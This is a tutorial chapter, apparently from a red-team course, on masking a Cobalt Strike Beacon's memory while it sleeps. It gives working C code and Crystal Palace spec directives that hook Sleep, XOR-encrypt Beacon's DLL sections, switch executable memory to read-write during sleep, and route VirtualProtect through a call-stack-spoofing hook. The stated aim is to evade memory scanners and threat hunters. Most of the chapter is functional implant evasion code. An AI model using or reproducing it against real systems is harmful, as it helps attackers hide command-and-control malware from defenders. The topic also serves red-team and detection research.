# Memory Obfuscation

We're already stripping some strings out of Beacon before we append it to the loader, and that helps defeat signatures that target those particular strings.  We can go a step further by obfuscating Beacon's memory while it's asleep, which makes Beacon even harder to find by memory scanners and threat hunters.  Furthermore, we can change RX memory to RW for the duration of the sleep cycle to obscure that anything is executing from this memory region.

The high-level steps are to:

- Hook KERNEL32$Sleep.
- Walk over Beacon's sections (.rdata, .text, etc).
- Obfuscate each section (XOR, RC4, whatever).
- Call the real Sleep function.
- De-obfuscate each section.
- Return control back to Beacon.

We have to do a bit of legwork first, as we need the loader to pass information about all the memory allocations that it makes to the PICO.  Otherwise, the PICO won't know what Beacon's memory addresses are to obfuscate them.

The following set of structures will enable us do that:

```c
typedef struct {
    PVOID  BaseAddress;
    SIZE_T Size;
    DWORD  CurrentProtect;
    DWORD  PreviousProtect;
} MEMORY_SECTION;

typedef struct {
    PVOID          BaseAddress;
    SIZE_T         Size;
    MEMORY_SECTION Sections [ 8 ];
} MEMORY_REGION;

typedef struct {
    MEMORY_REGION Pico;
    MEMORY_REGION Dll;
} MEMORY_LAYOUT;
```

memory.h

> [!INFO] Info
> We're also storing memory allocation information about our own PICO, which will be used for something coming up.

We'll also create _mask.h_ that we can use in the loader and PICO:

```c
void mask_memory ( MEMORY_LAYOUT * memory, BOOL mask );
```

mask.h

And then the implementation in another COFF (_mask.c_):

```c
#include <windows.h>
#include "memory.h"
#include "spoof.h"

DECLSPEC_IMPORT VOID WINAPI KERNEL32$Sleep          ( DWORD );
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$VirtualProtect ( LPVOID, SIZE_T, DWORD, PDWORD );

/*
 * a random key will get patched
 * in from the specification file
 */
char xorkey [ 128 ] = { 1 };

void apply_mask ( char * data, DWORD len )
{
    for ( DWORD i = 0; i < len; i++ )
    {
        data [ i ] ^= xorkey [ i % 128 ];
    }
}

BOOL is_writeable ( DWORD protection )
{
    if ( protection == PAGE_EXECUTE_READWRITE ||
         protection == PAGE_EXECUTE_WRITECOPY ||
         protection == PAGE_READWRITE ||
         protection == PAGE_WRITECOPY )
    {
        return TRUE;
    }

    return FALSE;
}

void xor_section ( MEMORY_SECTION * section, BOOL mask )
{
    /* if we're masking and the section needs to be made writeable */
    if ( mask == TRUE && is_writeable ( section->CurrentProtect ) == FALSE )
    {
        DWORD old_protect = 0;

        /* set the section permissions to RW */
        if ( KERNEL32$VirtualProtect ( section->BaseAddress, section->Size, PAGE_READWRITE, &old_protect ) )
        {
            /*
             * store the old protection so
             * it can be set back later
             */
            section->CurrentProtect  = PAGE_READWRITE;
            section->PreviousProtect = old_protect;
        }
    }

    if ( is_writeable ( section->CurrentProtect ) )
    {
        /* section is writeable, so XOR it */
        apply_mask ( section->BaseAddress, section->Size );
    }

    /* if we're unmasking and the section permissions need to be set back */
    if ( mask == FALSE && section->CurrentProtect != section->PreviousProtect )
    {
        DWORD old_protect = 0;

        /* set the section permissions back to PreviousProtect */
        if ( KERNEL32$VirtualProtect ( section->BaseAddress, section->Size, section->PreviousProtect, &old_protect ) )
        {
            section->CurrentProtect  = section->PreviousProtect;
            section->PreviousProtect = old_protect;
        }
    }
}

void xor_region ( MEMORY_REGION * region, BOOL mask )
{
    for ( int i = 0; i < 8; i++ )
    {
        /* XOR each section */
        xor_section ( &region->Sections [ i ], mask );
    }
}

void mask_memory ( MEMORY_LAYOUT * memory, BOOL mask )
{
    /* XOR the DLL region */
    xor_region ( &memory->Dll, mask );
}
```

mask.c

To pass the memory information from the loader, we'll add a new function to the PICO called _setup_memory_.  This will take a pointer to a `MEMORY_LAYOUT` structure that has been populated by the loader, and the PICO takes a copy.  It needs to copy the data (and not just store the pointer), because we expect the loader to be freed from memory once Beacon is running.

```c
#include <windows.h>
#include "memory.h"
#include "mask.h"
#include "spoof.h"
#include "tcg.h"

/* store as a global */
MEMORY_LAYOUT g_memory;

DECLSPEC_IMPORT VOID WINAPI KERNEL32$Sleep ( DWORD );

void setup_hooks ( IMPORTFUNCS * funcs )
{
    funcs->GetProcAddress = ( __typeof__ ( GetProcAddress ) * ) _GetProcAddress;
}

void setup_memory ( MEMORY_LAYOUT * layout )
{
    if ( layout != NULL ) {
        /*
         * take poiner from loader
         * and dereference a copy
         */
        g_memory = * layout;
    }
}

/*
 * throw this hook in here because
 * sharing a global across multiple
 * modules is still a bit of a headache
 */

VOID WINAPI _Sleep ( DWORD dwMilliseconds )
{
    FUNCTION_CALL call = { 0 };

    call.ptr  = ( PVOID ) ( KERNEL32$Sleep );
    call.argc = 1;

    call.args [ 0 ] = spoof_arg ( dwMilliseconds );

    /*
     * for performance reasons, only mask
     * memory if sleep time is equal to
     * or greater than 1 second
     */

    if ( dwMilliseconds >= 1000 ) {
        mask_memory ( &g_memory, TRUE );
    }

    spoof_call ( &call );

    if ( dwMilliseconds >= 1000 ) {
        mask_memory ( &g_memory, FALSE );
    }
}
```

pico.c

And now onto the loader - add the new tag and typedef so we can call the PICO's new exported function.

```c
int __tag_setup_memory ( );
typedef void ( * SETUP_MEMORY ) ( MEMORY_LAYOUT * layout );
```

loader.c

After the PICO has been loaded into memory, set the relevant memory information on the structure.

```c
/* load it into memory */
PicoLoad ( &funcs, pico_src, pico_dst->code, pico_dst->data );

/* make code section RX */
DWORD old_protect;
KERNEL32$VirtualProtect ( pico_dst->code, PicoCodeSize ( pico_src ), PAGE_EXECUTE_READ, &old_protect );

/* begin tracking memory allocations */
MEMORY_LAYOUT memory    = { 0 };

/* set the PICO's base address and total size */
memory.Pico.BaseAddress = ( PVOID ) ( pico_dst );
memory.Pico.Size        = sizeof ( PICO );

/* use section 0 for the data section */
memory.Pico.Sections[ 0 ].BaseAddress     = ( PVOID ) ( pico_dst->data );
memory.Pico.Sections[ 0 ].Size            = PicoDataSize ( pico_src );
memory.Pico.Sections[ 0 ].CurrentProtect  = PAGE_READWRITE;
memory.Pico.Sections[ 0 ].PreviousProtect = PAGE_READWRITE;

/* use section 1 for the code section */
memory.Pico.Sections[ 1 ].BaseAddress     = ( PVOID ) ( pico_dst->code );
memory.Pico.Sections[ 1 ].Size            = PicoCodeSize ( pico_src );
memory.Pico.Sections[ 1 ].CurrentProtect  = PAGE_EXECUTE_READ;
memory.Pico.Sections[ 1 ].PreviousProtect = PAGE_EXECUTE_READ;
```

Track the DLL's memory allocation after it's been loaded into memory.

```c
LoadDLL ( &dll_data, dll_src, dll_dst );

/* track dll's memory */
memory.Dll.BaseAddress = ( PVOID ) ( dll_dst );
memory.Dll.Size        = SizeOfDLL ( &dll_data );
```

To track each section, update _fix_section_permissions_ to take a pointer to the MEMORY_REGION structure, and set the memory permissions of each section as we go.

```c
void fix_section_permissions ( DLLDATA * dll, char * src, char * dst, MEMORY_REGION * region )
{
    DWORD                  section_count = dll->NtHeaders->FileHeader.NumberOfSections;
    IMAGE_SECTION_HEADER * section_hdr   = NULL;
    void                 * section_dst   = NULL;
    DWORD                  section_size  = 0;
    DWORD                  new_protect   = 0;
    DWORD                  old_protect   = 0;

    section_hdr  = ( IMAGE_SECTION_HEADER * ) PTR_OFFSET ( dll->OptionalHeader, dll->NtHeaders->FileHeader.SizeOfOptionalHeader );

    for ( int i = 0; i < section_count; i++ )
    {
        ...

        /* set new permission */
        KERNEL32$VirtualProtect ( section_dst, section_size, new_protect, &old_protect );

        /* track memory */
        region->Sections[ i ].BaseAddress     = section_dst;
        region->Sections[ i ].Size            = section_size;
        region->Sections[ i ].CurrentProtect  = new_protect;
        region->Sections[ i ].PreviousProtect = new_protect;

        /* advance to section */
        section_hdr++;
    }
}
```

When calling this function, remember pass the DLL's memory region.

```c
fix_section_permissions ( &dll_data, dll_src, dll_dst, &memory.Dll );
```

At this point, all the memory allocations have been done, so the information can be passed to the PICO via the exported function.

```c
/* call setup_memory to give PICO the memory info */
( ( SETUP_MEMORY ) PicoGetExport ( pico_src, pico_dst->code, __tag_setup_memory ( ) ) ) ( &memory );
```

To tie this together in the spec file, we load and merge _mask.x64.o;_ generate a random XOR key and patch it into the _xorkey_ char array; export the _setup_memory_ function, and add the hook for Sleep.

```bash
# merge mask
load "bin/mask.x64.o"
    merge

# generate and patch in a random key
generate $KEY 128
patch "xorkey" $KEY

# export setup_memory
exportfunc "setup_memory" "__tag_setup_memory"

# add hook for Sleep
addhook "KERNEL32$Sleep" "_Sleep"
```

pico.spec

The following is a side-by-side comparison of an obfuscated and de-obfuscated .text section.

![image](image removed)

## Call stacks

An easy trap to fall into (because I did), is assuming that the VirtualProtect calls made by the _xor_section_ function will be pushed through our call stack spoofing proxy - because they won't be.  The addhook command in Crystal Palace applies hooks via the ___resolve_hook()_ intrinsic, which is implemented **inside** the PICO.  It is therefore not available to the loader when _PicoLoad_ is called to load that PICO in the first place - the loader will still be using the normal GetProcAddress API.  This means that the VirtualProtect DFR references in the PICO will still point to the real API, rather than the hooked function.

Fortunately, the solution to this is rather simple - as we can just use the attach command in _pico.spec_ to ensure these API calls are redirected to the hook function:

```bash
x64:
    load "bin/pico.x64.o"
        make object +disco

    # merge the hook functions
    load "bin/hooks.x64.o"
        merge

    # merge the call stack spoofing
    load "bin/spoof.x64.o"
        merge

    # merge the asm stub
    load "bin/draugr.x64.bin"
        linkfunc "draugr_stub"

    # merge mask
    load "bin/mask.x64.o"
        merge

    # generate and patch in a random key
    generate $KEY 128
    patch "xorkey" $KEY

    # export setup_hooks and setup_memory
    exportfunc "setup_hooks"  "__tag_setup_hooks"
    exportfunc "setup_memory" "__tag_setup_memory"

    # hook functions in the DLL
    addhook "WININET$InternetConnectA"    "_InternetConnectA"
    addhook "KERNEL32$Sleep"              "_Sleep"

    # hook functions in pico
    attach "KERNEL32$VirtualProtect" "_VirtualProtect"  # this is needed to hook VirtualProtect in mask.c

    mergelib "../libtcg.x64.zip"

    export
```

pico.spec
